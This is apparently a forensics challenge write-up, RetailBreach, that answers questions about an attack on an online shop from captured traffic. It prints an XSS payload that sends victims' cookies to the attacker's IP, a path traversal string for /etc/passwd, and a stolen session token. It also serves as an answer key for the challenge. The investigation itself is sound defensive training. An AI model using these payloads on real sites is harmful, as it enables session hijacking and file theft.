# RetailBreach

# Scenario 
> In recent days, ShopSphere, a prominent online retail platform, has experienced unusual administrative login activity during late-night hours. These logins coincide with an influx of customer complaints about unexplained account anomalies, raising concerns about a potential security breach. Initial observations suggest unauthorized access to administrative accounts, potentially indicating deeper system compromise.
>
> Your mission is to investigate the captured network traffic to determine the nature and source of the breach. Identifying how the attackers infiltrated the system and pinpointing their methods will be critical to understanding the attack's scope and mitigating its impact.

# Q1: Identifying an attacker's IP address is crucial for mapping the attack's extent and planning an effective response. What is the attacker's IP address?

To identify the potential attacker's IP address, we first examined the captured network traffic using Wireshark's Statistics → Conversations feature.

This view provides an overview of network communications, including the source and destination IP addresses, packet counts, and transferred data.

<img width="1303" height="174" alt="image" src="https://github.com/user-attachments/assets/dff5aef9-1815-4c83-9b12-8fc3e20c85aa" />

Among the observed conversations, an interesting communication was identified between the following IP addresses:

- 111.224.180.128
- 73.124.17.52

To determine which address belonged to the attacker, we further examined the HTTP traffic exchanged between these hosts.

<img width="863" height="149" alt="image" src="https://github.com/user-attachments/assets/8da74388-1cf4-4c4d-bfa5-755cd907746b" />

The analysis revealed that 73.124.17.52 was responding to HTTP requests, indicating that it was acting as the server. Consequently, 111.224.180.128 was identified as the source of the suspicious requests and the likely attacker.

Ans: `111.224.180.128`

# Q2: The attacker used a directory brute-forcing tool to discover hidden paths. Which tool did the attacker use to perform the brute-forcing?

<img width="926" height="250" alt="image" src="https://github.com/user-attachments/assets/b0b5b0ac-25d6-4c1d-b2c6-1e0ed0fdf0f3" />

Ans: `gobuster`

# Q3: Cross-Site Scripting (XSS) allows attackers to inject malicious scripts into web pages viewed by users. Can you specify the XSS payload that the attacker used to compromise the integrity of the web application?

<img width="1094" height="198" alt="image" src="https://github.com/user-attachments/assets/57246892-905d-460b-848c-c4c310a57404" />

<img width="865" height="806" alt="image" src="https://github.com/user-attachments/assets/112e073a-ba32-4509-b32c-5931e4ae166b" />

Ans: `<script>fetch('http://111.224.180.128/' + document.cookie);</script>`

# Q4: Pinpointing the exact moment an admin user encounters the injected malicious script is crucial for understanding the timeline of a security breach. Can you provide the UTC timestamp when the admin user first visited the page containing the injected malicious script?

<img width="971" height="119" alt="image" src="https://github.com/user-attachments/assets/bdde07e3-c429-4c99-9019-9de74448efd1" />

<img width="913" height="777" alt="image" src="https://github.com/user-attachments/assets/d1e3df61-240f-4c82-b27c-6b91de082019" />

Ans: `2024-03-29 12:09`

# Q5: The theft of a session token through XSS is a serious security breach that allows unauthorized access. Can you provide the session token that the attacker acquired and used for this unauthorized access?

<img width="1282" height="766" alt="image" src="https://github.com/user-attachments/assets/6abc3a47-f8d9-4a9b-8d45-8cb59c8c3259" />

Ans: `lqkctf24s9h9lg67teu8uevn3q`

# Q6: Identifying which scripts have been exploited is crucial for mitigating vulnerabilities in a web application. What is the name of the script that was exploited by the attacker?

<img width="1266" height="188" alt="image" src="https://github.com/user-attachments/assets/a62355f2-7511-4ab6-b459-9e100b652b15" />

Ans: `log_viewer.php`

# Q7: Exploiting vulnerabilities to access sensitive system files is a common tactic used by attackers. Can you identify the specific payload the attacker used to access a sensitive system file?

previous ss

Ans: `../../../../../etc/passwd`




